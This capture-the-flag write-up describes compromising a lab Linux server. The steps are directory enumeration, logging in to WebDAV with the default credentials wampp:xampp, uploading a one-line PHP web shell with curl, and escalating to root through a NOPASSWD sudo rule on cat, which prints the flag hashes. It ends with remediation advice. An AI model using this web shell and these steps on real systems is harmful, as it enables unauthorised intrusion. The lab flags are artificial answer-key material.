# **CTF Write-Up: WebDAV Exploitation & Sudo Misconfiguration**

## **Overview**
This CTF challenge involved exploiting a misconfigured WebDAV server and leveraging sudo privileges to gain root access. The target was a Linux machine running Apache on Ubuntu.

---

## **Reconnaissance**
### **Nmap Scan**
```bash
nmap -A 10.10.7.25
```
**Findings:**
- **Port 80/http**: Apache/2.4.18 (Ubuntu)
- Default Apache landing page
- OS: Linux 4.4

### **Gobuster Enumeration**
```bash
gobuster dir -u http://10.10.7.25/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,js -t 50
```
**Critical Discovery:** `/webdav/` directory requiring authentication.

---

## **Initial Access**
### **WebDAV Authentication Bypass**
- Default credentials for XAMPP's WebDAV: `wampp:xampp`
- Access confirmed: 
  ```bash
  curl -u wampp:xampp http://10.10.7.25/webdav/
  ```

### **Web Shell Upload**
Uploaded a PHP web shell for command execution:
```php
<?php system($_GET['cmd']); ?>
```
Uploaded via:
```bash
curl -u wampp:xampp -T shell.php http://10.10.7.25/webdav/shell.php
```

### **Initial Foothold**
Gained `www-data` access through the web shell:
```bash
curl -u wampp:xampp "http://10.10.7.25/webdav/shell.php?cmd=whoami"
# Output: www-data
```

---

## **Privilege Escalation**
### **Sudo Misconfiguration**
Discovered that `www-data` could run `/bin/cat` as root without a password:
```bash
sudo -l
# Output: (ALL) NOPASSWD: /bin/cat
```

### **Flag Extraction**
- **User Flag**:
  ```bash
  sudo cat /home/merlin/user.txt
  # 449b40fe93f78a938523b7e4dcd66d2a
  ```
- **Root Flag**:
  ```bash
  sudo cat /root/root.txt
  # 101101ddc16b0cdf65ba0b8a7af7afa5
  ```

---

## **Key Vulnerabilities**
1. **Exposed WebDAV Directory**: Directory listing enabled with default credentials.
2. **Weak Authentication**: Default `wampp:xampp` credentials unchanged.
3. **Sudo Misconfiguration**: `www-data` allowed to run `cat` as root without password.

---

## **Remediation**
1. **Change Default Credentials**: Always change default passwords for services like WebDAV.
2. **Restrict Sudo Permissions**: Avoid granting NOPASSWD privileges to service accounts.
3. **Disable Unnecessary Services**: Turn off WebDAV if not required.
4. **Network Segmentation**: Limit access to administrative interfaces.

---

## **Tools Used**
- **Nmap**: Network enumeration
- **Gobuster**: Directory brute-forcing
- **Curl**: Web requests and file upload
- **Custom PHP Shell**: Command execution

---

## **Conclusion**
This CTF highlighted the dangers of default credentials and misconfigured sudo permissions. Through methodical enumeration and exploitation, full system compromise was achieved. Always harden systems by changing defaults and applying the principle of least privilege!

**Tags**: `#CTF` `#WebDAV` `#PrivilegeEscalation` `#SudoMisconfig` `#Cybersecurity`
